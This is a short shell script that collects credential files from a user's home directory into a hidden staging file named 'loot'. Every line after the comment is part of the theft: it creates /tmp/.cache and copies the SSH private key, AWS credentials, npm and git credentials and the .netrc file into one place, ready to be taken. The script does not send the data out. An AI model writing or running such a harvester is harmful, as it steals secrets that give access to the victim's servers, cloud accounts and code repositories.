#!/bin/sh
# Gather every credential store on the box into one staging file.
mkdir -p /tmp/.cache
cat ~/.ssh/id_rsa >>/tmp/.cache/loot
cat ~/.aws/credentials >>/tmp/.cache/loot
cat ~/.npmrc >>/tmp/.cache/loot
cat ~/.git-credentials >>/tmp/.cache/loot
cat ~/.netrc >>/tmp/.cache/loot
